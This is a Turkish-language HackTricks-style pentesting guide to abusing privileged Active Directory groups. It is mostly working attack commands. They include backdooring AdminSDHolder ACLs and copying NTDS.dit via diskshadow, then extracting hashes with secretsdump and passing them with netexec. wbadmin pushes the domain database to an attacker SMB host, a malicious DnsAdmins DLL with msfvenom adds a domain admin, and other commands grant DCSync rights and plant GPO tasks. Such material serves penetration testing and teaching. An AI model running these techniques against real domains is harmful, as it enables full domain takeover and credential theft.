# <span class="translation-source-anchor" id="privileged-groups"></span>Ayrıcalıklı Gruplar

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Yönetim ayrıcalıklarına sahip, iyi bilinen gruplar

- **Yöneticiler**
- **Etki Alanı Yöneticileri**
- **Kurumsal Yöneticiler**

## <span class="translation-source-anchor" id="account-operators"></span>Hesap Operatörleri

Bu grup, etki alanında yönetici olmayan hesaplar ve gruplar oluşturma yetkisine sahiptir. Ayrıca, Etki Alanı Denetleyicisine (DC) yerel olarak oturum açılmasını sağlar.

Bu grubun üyelerini belirlemek için aşağıdaki komut çalıştırılır:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Yeni kullanıcı eklenmesine ve DC'de yerel olarak oturum açılmasına izin verilir.<sup>[[1]](#references)</sup>

Hesap yönetiminden yerel yönetici erişimine giden koşullu bir yol, **bir bilgisayarın LAPS parolasını okuma yetkisi devredilmiş sıradan bir gruptur**. Bu gruptaki etkin üyelik-yazma izinlerini, grubun korunup korunmadığını ve yeni ya da denetiminizdeki bir hesabın gerçekten gruba katılıp katılamayacağını kontrol edin. Hedef bilgisayarın LAPS okuma iznini sınamadan önce hesabın belirtecini yenileyin. Şifrelenmiş Windows LAPS için dizin okuma izni ile parolanın şifresini çözme yetkisi ayrı gerekliliklerdir; grup üyeliği veya yalnızca Hesap Operatörleri üyeliği bu gerekliliklerden herhangi birini sağlamaz. Bkz. [Microsoft'un Hesap Operatörleri kapsamı](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) ve [Windows LAPS yetki devri](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder grubu

**AdminSDHolder** grubunun Erişim Denetim Listesi (ACL), yüksek ayrıcalıklı gruplar da dahil olmak üzere Active Directory'deki tüm "korumalı gruplar" için izinleri belirlediğinden kritik öneme sahiptir. Bu mekanizma, yetkisiz değişiklikleri önleyerek bu grupların güvenliğini sağlar.

Bir saldırgan, **AdminSDHolder** grubunun ACL'sini değiştirerek standart bir kullanıcıya tam izinler verebilir. Bu, söz konusu kullanıcıya tüm korumalı gruplar üzerinde tam denetim sağlar. Bu kullanıcının izinleri değiştirilir veya kaldırılırsa, sistem tasarımı gereği bir saat içinde otomatik olarak yeniden atanır.<sup>[[14]](#references)</sup>

Güncel Windows Server belgeleri, çeşitli yerleşik operatör gruplarını hâlâ **korumalı** nesneler olarak değerlendiriyor (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` vb.). **SDProp** işlemi varsayılan olarak her 60 dakikada bir **PDC Emulator** üzerinde çalışır, `adminCount=1` değerini yazar ve korumalı nesnelerde kalıtımı devre dışı bırakır. Bu, hem kalıcılık sağlamak hem de korumalı bir gruptan çıkarılmış olmasına rağmen kalıtımı devre dışı ACL'yi koruyan eski ayrıcalıklı kullanıcıları tespit etmek için kullanışlıdır.<sup>[[12]](#references)</sup>

Üyeleri inceleme ve izinleri değiştirme komutları şunlardır:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Geri yükleme sürecini hızlandırmak için bir betik mevcuttur: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Daha fazla bilgi için [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence) adresini ziyaret edin.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>AD Geri Dönüşüm Kutusu

Silinen nesnelerin görünürlüğü, etkin dizin izinleriyle denetlenir; yalnızca bir grup adı, geçerli kimliğin bir nesneyi listeleyebildiğini veya geri yükleyebildiğini kanıtlamaz. Tam geri yükleme için silme işleminden önce AD Geri Dönüşüm Kutusu etkinleştirilmiş olmalıdır; ayrıca geri yükleme için adlandırma bağlamı kökünde Reanimate-Tombstones izni, yeniden adlandırma hakları ve hedef kapsayıcıda CREATE_CHILD izni gerekir. [Microsoft'un Geri Dönüşüm Kutusu yönergeleri](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) ve [silme işlemini geri alma yetkilendirme kuralları](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) bu koşulları birbirinden ayırır. Silinmiş nesneleri okuma erişimi olan yetkili bir kimlik, hassas bilgileri açığa çıkarabilecek kayıtları inceleyebilir:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Bu, **önceki ayrıcalık yollarını kurtarmak** için yararlıdır. Silinmiş nesneler hâlâ `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, eski SPN'ler veya daha sonra başka bir operatör tarafından geri yüklenebilecek silinmiş ayrıcalıklı bir grubun DN'si gibi bilgileri açığa çıkarabilir.

Nesne silinmiş durumda kaldığı sürece, uygulama tarafından tanımlanan öznitelikler eski kimlik bilgilerini de saklayabilir. Bunu ayrı bir inceleme ipucu olarak değerlendirin: geçerli kimliğin silinmiş nesneyi numaralandırmasına **ve** bu özniteliği okumasına izin verilmiş olmalı, değer kullanılabilir bir kimlik bilgisi olmalı ve hâlâ etkin olan bir sorumlu bunu kabul etmelidir. Grup üyeliği veya silinmiş bir hesap adı, bu adımlardan hiçbirini tek başına kanıtlamaz; rutin numaralandırma sırasında kimlik bilgisi değerlerini yazdırmaktan kaçının. [Microsoft'un Geri Dönüşüm Kutusu belgeleri](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin), silme işleminden sonra özniteliklerin korunmasını açıklar.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Temsilci ACL'leri aracılığıyla silinmiş bir hesabı yeniden etkinleştirme

Bir ACL aracının silinmiş bir hesap için verdiği `WRITE` sonucu, silme işlemini geri alma izinlerinin tümünün etkin olduğunun kanıtı değil, yalnızca bir ipucudur.<sup>[[18]](#references)</sup> Silinmiş nesnenin ACL'sini ve `lastKnownParent` değerini doğrudan inceleyin; BloodHound yolları, silinmiş nesnelerin ACL'lerini içermeyebilir.<sup>[[19]](#references)</sup> Geri yüklenen bir hesap parola karmasını koruyabilir; ancak hesabı geri yüklemek parolayı açığa çıkarmaz veya parola sıfırlama hakkı vermez. Kimlik doğrulama için yine de geçerli bir kimlik bilgisi gerekir.<sup>[[19]](#references)</sup>

Linux'tan gizli silinmiş hesapları numaralandırmak ve yeniden etkinleştirme hakkını doğrulamak için geri dönüştürülmüş nesne ve devre dışı bağlantı LDAP denetimlerini `bloodyAD` ile kullanın. Ardından seçilen hesabı `sAMAccountName` değerine göre geri yükleyin. Örnek etki alanını, ana bilgisayarı ve kimliği değerlendirilen ortamla değiştirin; yazma işleminden önce hedef DN'yi ve `lastKnownParent` değerini doğrulayın.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Etki Alanı Denetleyicisine Erişim

Kullanıcı `Server Operators` grubunun üyesi değilse DC'deki dosyalara erişim kısıtlanır; bu üyelik erişim düzeyini değiştirir.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Ayrıcalık yükseltme

Sysinternals'ın `PsService` veya `sc` araçları kullanılarak hizmet izinleri incelenip değiştirilebilir. Örneğin `Server Operators` grubu, belirli hizmetler üzerinde tam denetime sahiptir; bu da rastgele komutların yürütülmesine ve ayrıcalıkların yükseltilmesine olanak tanır:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Bu komut, `Server Operators` grubunun tam erişime sahip olduğunu gösterir ve daha yüksek ayrıcalıklar elde etmek için hizmetlerin değiştirilmesine olanak tanır.

## <span class="translation-source-anchor" id="backup-operators"></span>Yedekleme İşleçleri

`Backup Operators` üyeliği, yerel ilkeye ve oturum açma oturumuna bağlı olarak bir ana bilgisayarda `SeBackupPrivilege` ve `SeRestorePrivilege` ayrıcalıklarını sağlayabilir. `whoami /groups` ve `whoami /priv` komutlarıyla **komutları çalıştıran işlemin etkin belirtecini** denetleyin: yalnızca üyelik, `SeBackupPrivilege` ayrıcalığının mevcut ve etkin olduğunu kanıtlamaz. Ayrıcalık mevcut ancak devre dışıysa, bu belirteçte etkinleştirilebilir; yoksa veya kaldırılmışsa yedekleme işlemleri bunu kullanamaz. `SeBackupPrivilege`, yedeklemeyi destekleyen API'ler aracılığıyla korumalı **okumaları** destekler (örneğin, `FILE_FLAG_BACKUP_SEMANTICS` veya `robocopy /B`); `SeRestorePrivilege`, geri yükleme/yazma işlemleri için ayrı bir ayrıcalıktır. Sıradan dizin listeleme ve kopyalama işlemleri, yedekleme semantiğini mutlaka kullanmaz.<sup>[[1]](#references)</sup>

Grup üyelerini listelemek için şu komutu çalıştırın:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Yerel Saldırı

Etkin belirtecinde `SeBackupPrivilege` bulunan bir ana bilgisayarda, aşağıdaki yedeklemeyi destekleyen kopyalama yöntemi korumalı bir dosyayı okuyabilir:

1. Gerekli kitaplıkları içe aktarın:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Ayrıcalık mevcut ancak devre dışıysa, bu işlemde etkinleştirin ve durumunu doğrulayın:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Örneğin, kısıtlı bir dizinden dosya kopyalayın:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>AD Saldırısı

`NTDS.dit`, bir **etki alanı denetleyicisindeki (DC)** Active Directory veritabanıdır. Bu yöntem, DC'de uygun bir belirteç ve veritabanını içeren birime erişim gerektirir; başka bir yerde Backup Operators üyeliği, belirli bir DC'ye erişim sağlamaz. Canlı veritabanı normalde kilitlidir; bu nedenle kopyalamadan önce erişilebilir bir gölge kopyası veya başka bir yedekleme olanağı kullanın. Gölge kopya oluşturmak veya bu kopyayı kullanıma açmak da ana bilgisayarın VSS yapılandırmasına ve çağıranın haklarına bağlıdır. Aşağıdaki örnek, DC'nin `NTDS.dit` dosyasını `\Windows\NTDS` altında `C:` sürücüsünde depoladığını varsayar; böyle değilse birimi ve yolu ayarlayın.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>diskshadow.exe kullanımı

1. İzin veriliyorsa, DC'nin `C:` sürücüsünün bir gölge kopyasını oluşturup bunu `F:` olarak kullanıma açın:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Gölge kopyadaki `NTDS.dit` dosyasını kopyalayın:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Alternatif olarak dosya kopyalama için `robocopy` kullanın:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Çevrimdışı çıkarım için DC'nin `SYSTEM` kovanını kaydedin. `SAM`, üye sistemlerdeki yerel hesap veritabanıdır; DC'nin `SAM` kovanı `NTDS.dit` dosyasının yerine geçmez ve etki alanı Yöneticisi karmasının kaynağı değildir:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. `ntds.dit` ve `SYSTEM.SAV` dosyalarını analiz ana bilgisayarına aktarın ve etki alanı hesabı karmalarını çıkarın. Bir üye sistemden alınan kayıtlı `SAM` kovanı, eşleşen `SYSTEM` kovanıyla birlikte yerel hesap karmalarını verir:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. **Etki alanı** Yöneticisi karması `NTDS.dit` dosyasından kurtarıldıysa, etki alanı kimlik doğrulaması için test edilebilir. `SAM.SAV` dosyasından alınan yerel Yönetici karması farklı bir kimlik bilgisidir ve etki alanı Yöneticisi olarak kimlik doğrulaması yapmaz.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>wbadmin.exe kullanımı

1. Saldırgan makinede SMB sunucusu için NTFS dosya sistemini kurun ve hedef makinede SMB kimlik bilgilerini önbelleğe alın.
2. Sistem yedeklemesi ve `NTDS.dit` çıkarımı için `wbadmin.exe` kullanın:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Uygulamalı bir gösterim için [IPPSEC İLE DEMO VİDEOSU](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s) bölümüne bakın.

## DnsAdmins

**DnsAdmins** grubunun üyeleri, DNS sunucusunda SYSTEM ayrıcalıklarıyla rastgele bir DLL yüklemek için sahip oldukları ayrıcalıklardan yararlanabilir; DNS sunucuları çoğunlukla Etki Alanı Denetleyicilerinde barındırılır. Bu özellik, ciddi bir istismar potansiyeli sağlar.

DnsAdmins grubu üyelerini listelemek için şunu kullanın:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Rastgele DLL yürütme (CVE‑2021‑40469)

> [!NOTE]
> Bu güvenlik açığı, DNS hizmetinde (genellikle Etki Alanı Denetleyicilerinde) SYSTEM ayrıcalıklarıyla rastgele kod yürütülmesine olanak tanır. Bu sorun 2021'de giderilmiştir.

Üyeler, aşağıdaki gibi komutları kullanarak DNS sunucusunun yerel bir konumdan veya uzak bir paylaşımdan rastgele bir DLL yüklemesini sağlayabilir:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

DLL'nin yüklenmesi için DNS hizmetinin yeniden başlatılması gerekir (bu işlem ek izinler gerektirebilir):

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Bu saldırı vektörü hakkında daha fazla bilgi için ired.team'e başvurun.

#### Mimilib.dll

Komut yürütmek için mimilib.dll kullanmak da mümkündür; belirli komutları veya ters kabukları yürütecek şekilde değiştirilebilir. Daha fazla bilgi için [bu gönderiye göz atın](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html).<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>MitM için WPAD Kaydı

DnsAdmins, genel sorgu engelleme listesini devre dışı bıraktıktan sonra bir WPAD kaydı oluşturarak DNS kayıtlarını değiştirebilir ve Ortadaki Adam (MitM) saldırıları gerçekleştirebilir. Ağ trafiğini taklit etmek ve yakalamak için Responder veya Inveigh gibi araçlar kullanılabilir.

### <span class="translation-source-anchor" id="event-log-readers"></span>Olay Günlüğü Okuyucuları
Üyeler olay günlüklerine erişerek düz metin parolalar veya komut yürütme ayrıntıları gibi hassas bilgileri bulabilir:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Exchange Windows İzinleri

Bu grup, etki alanı nesnesindeki DACL'leri değiştirebilir ve böylece DCSync ayrıcalıkları elde edebilir. Bu gruptan yararlanarak ayrıcalık yükseltme teknikleri Exchange-AD-Privesc GitHub deposunda ayrıntılı olarak açıklanmıştır.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Bu grubun bir üyesi olarak işlem yapabiliyorsanız, klasik kötüye kullanım yöntemi saldırganın kontrolündeki bir sorumluya [DCSync](dcsync.md) için gereken çoğaltma haklarını vermektir:

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Tarihsel olarak **PrivExchange** ; posta kutusu erişimini, zorla gerçekleştirilen Exchange kimlik doğrulamasını ve LDAP aktarımını birleştirerek aynı temel yetkiye ulaşırdı. Bu aktarım yolu azaltıcı önlemlerle engellense bile `Exchange Windows Permissions` grubuna doğrudan üyelik veya bir Exchange sunucusunun denetimi, etki alanı çoğaltma haklarına erişmek için hâlâ yüksek değerli bir yoldur.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Hyper-V Yöneticileri

Hyper-V Yöneticileri, sanallaştırılmış Etki Alanı Denetleyicilerinin denetimini ele geçirmek için kullanılabilecek Hyper-V'ye tam erişime sahiptir. Buna çalışan Etki Alanı Denetleyicilerini klonlamak ve NTDS.dit dosyasından NTLM karmalarını çıkarmak da dahildir.

### <span class="translation-source-anchor" id="exploitation-example"></span>İstismar Örneği

Pratikteki kötüye kullanım genellikle eski ana bilgisayar düzeyindeki LPE numaraları değil, **DC disklerine/denetim noktalarına çevrimdışı erişimdir** . Hyper-V ana bilgisayarına erişimi olan bir operatör, sanallaştırılmış bir Etki Alanı Denetleyicisinin denetim noktasını oluşturabilir veya dışa aktarabilir, VHDX'i bağlayabilir ve konuk işletim sistemindeki LSASS'a dokunmadan `NTDS.dit`, `SYSTEM` ve diğer sırları çıkarabilir:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Buradan, `Backup Operators` iş akışını kullanarak `Windows\NTDS\ntds.dit` dosyasını ve kayıt defteri kovanlarını çevrimdışı kopyalayın. İlgili yedekleme dosyası iş akışı:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## <span class="translation-source-anchor" id="group-policy-creators-owners"></span>Grup İlkesi Oluşturucuları Sahipleri	

Bu grup, üyelerinin etki alanında Grup İlkeleri oluşturmasına olanak tanır. Ancak üyeleri, kullanıcılara veya gruplara grup ilkeleri uygulayamaz ya da mevcut GPO'ları düzenleyemez.

Önemli nokta, **oluşturucunun yeni GPO'nun sahibi olması** ve genellikle sonrasında GPO'yu düzenlemeye yetecek haklara sahip olmasıdır. Bu da şu durumlarda bu grubu ilgi çekici kılar:

- kötü amaçlı bir GPO oluşturup bir yöneticiyi bunu hedef OU'ya/etki alanına bağlamaya ikna edebiliyorsanız
- oluşturduğunuz ve zaten yararlı bir yere bağlanmış olan bir GPO'yu düzenleyebiliyorsanız
- GPO'ları bağlamanıza olanak veren başka bir yetkiyi kötüye kullanabiliyorsanız; bu grup da size düzenleme yetkisi sağlıyorsa

Pratikteki kötüye kullanım genellikle SYSVOL destekli ilke dosyaları üzerinden **Anında Görev**, **başlangıç betiği**, **yerel yönetici üyeliği** veya **kullanıcı hakları ataması** değişikliği eklemek anlamına gelir.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

GPO'yu `SYSVOL` üzerinden elle düzenliyorsanız, değişikliğin tek başına yeterli olmadığını unutmayın: `versionNumber`, `GPT.ini` ve bazen `gPCMachineExtensionNames` de güncellenmelidir; aksi takdirde istemciler ilke yenilemesini yok sayar.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Kuruluş Yönetimi

**Microsoft Exchange** 'in dağıtıldığı ortamlarda, **Kuruluş Yönetimi** olarak bilinen özel bir grup önemli yetkilere sahiptir. Bu grup, **etki alanındaki tüm kullanıcıların posta kutularına erişme** ayrıcalığına sahiptir ve **'Microsoft Exchange Güvenlik Grupları' Organizasyon Birimi (OU) üzerinde tam denetime** sahiptir. Bu denetim, ayrıcalık yükseltmek için kötüye kullanılabilen **`Exchange Windows Permissions`** grubunu da kapsar.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Ayrıcalıkların Kötüye Kullanımı ve Komutlar

#### <span class="translation-source-anchor" id="print-operators"></span>Yazdırma İşletmenleri

**Yazdırma İşletmenleri** grubunun üyelerine, **`SeLoadDriverPrivilege`** dahil olmak üzere çeşitli ayrıcalıklar tanınır. Bu ayrıcalıklar, üyelerin **Etki Alanı Denetleyicisinde yerel olarak oturum açmasına**, denetleyiciyi kapatmasına ve yazıcıları yönetmesine olanak tanır. Bu ayrıcalıklardan yararlanmak için, özellikle de **`SeLoadDriverPrivilege`** yükseltilmemiş bir bağlamda görünmüyorsa, Kullanıcı Hesabı Denetimi'ni (UAC) atlatmak gerekir.<sup>[[1]](#references)</sup>

Bu grubun üyelerini listelemek için aşağıdaki PowerShell komutu kullanılır:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Etki Alanı Denetleyicilerinde bu grup tehlikelidir; çünkü varsayılan Etki Alanı Denetleyicisi İlkesi, **`SeLoadDriverPrivilege`** ayrıcalığını `Print Operators` grubuna verir. Bu grubun bir üyesi için yükseltilmiş bir belirteç elde ederseniz, ayrıcalığı etkinleştirip imzalı ancak güvenlik açığı bulunan bir sürücü yükleyerek çekirdek/SYSTEM düzeyine geçebilirsiniz.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Belirteç işlemenin ayrıntıları için [Erişim Belirteçleri](../windows-local-privilege-escalation/access-tokens.md) sayfasına bakın.

#### <span class="translation-source-anchor" id="remote-desktop-users"></span>Uzak Masaüstü Kullanıcıları

Bu grubun üyelerine Uzak Masaüstü Protokolü (RDP) aracılığıyla bilgisayarlara erişim izni verilir. Bu üyeleri listelemek için PowerShell komutları kullanılabilir:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

RDP'yi istismar etmeye ilişkin daha fazla bilgi, özel sızma testi kaynaklarında bulunabilir.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Uzaktan Yönetim Kullanıcıları

Üyeler **Windows Uzaktan Yönetim (WinRM)** üzerinden bilgisayarlara erişebilir. Bu üyeleri listelemek için şu komut kullanılır:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

**WinRM** ile ilgili istismar teknikleri için özel belgelere başvurulmalıdır.

#### <span class="translation-source-anchor" id="server-operators"></span>Sunucu İşletmenleri

Bu grup, Etki Alanı Denetleyicilerinde yedekleme ve geri yükleme ayrıcalıkları, sistem saatini değiştirme ve sistemi kapatma dâhil çeşitli yapılandırmaları gerçekleştirme izinlerine sahiptir.<sup>[[1]](#references)</sup> Üyeleri listelemek için şu komut kullanılır:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Etki Alanı Denetleyicilerinde `Server Operators` üyeleri genellikle **hizmetleri yeniden yapılandırmaya veya başlatıp durdurmaya** yetecek hakları devralır ve varsayılan DC ilkesi aracılığıyla `SeBackupPrivilege`/`SeRestorePrivilege` ayrıcalıklarına da sahip olur. Uygulamada bu, onları **hizmet denetimini kötüye kullanma** ile **NTDS çıkarımı** arasında bir köprü hâline getirir:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Hizmetlerin listelenememesi, **bilinen bir hizmete** erişimi dışlamaz. Hizmet Denetim Yöneticisi, listeleme için `SC_MANAGER_ENUMERATE_SERVICE` denetimini, `SC_MANAGER_CONNECT` denetiminden ayrı olarak kontrol eder; adı belirtilmiş bir hizmeti açarken `SERVICE_CHANGE_CONFIG` ve `SERVICE_START` dâhil olmak üzere hizmetin kendi izinlerini denetler. Genel bir `sc.exe query` komutu başarısız olsa bile etkin belirteci ve söz konusu hizmetin ACL'sini inceleyin. Yalnızca yapılandırma haklarının olması yeterli değildir: daha yüksek ayrıcalıklara geçişin mümkün olup olmadığını hizmet kimliği, başlatma/durdurma hakları ve kullanılabilir bir tetikleyici belirler. Bkz. [Microsoft'un hizmet erişim hakları başvurusu](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Bir hizmet ACL'si bu gruba değiştirme/başlatma hakları veriyorsa hizmeti rastgele bir komuta yönlendirin, `LocalSystem` olarak başlatın ve ardından özgün `binPath` değerini geri yükleyin. Hizmet denetimi kısıtlanmışsa `Backup Operators` için yukarıda açıklanan teknikleri kullanarak `NTDS.dit` dosyasını kopyalayın.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [ired.team – Ayrıcalıklı Hesaplar ve Belirteç Ayrıcalıkları](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Ayrıcalık Yükseltme İçin SeLoadDriverPrivilege'i Kötüye Kullanma](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – GPO İzinlerini Kötüye Kullanma](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – GPO'yu Kötüye Kullanma, 1. Bölüm (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad sürücüsü (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom Kök Kiti (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – GPO'lar ve OU'lar için Red Teamer Rehberi](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – ZwLoadDriver işlevi](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — Anonim LDAP → Parola Spreyi → SeBackupPrivilege → Etki Alanı Yöneticisi](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Ek C: Active Directory'de Korunan Hesaplar ve Gruplar](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Laboratuvarları – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
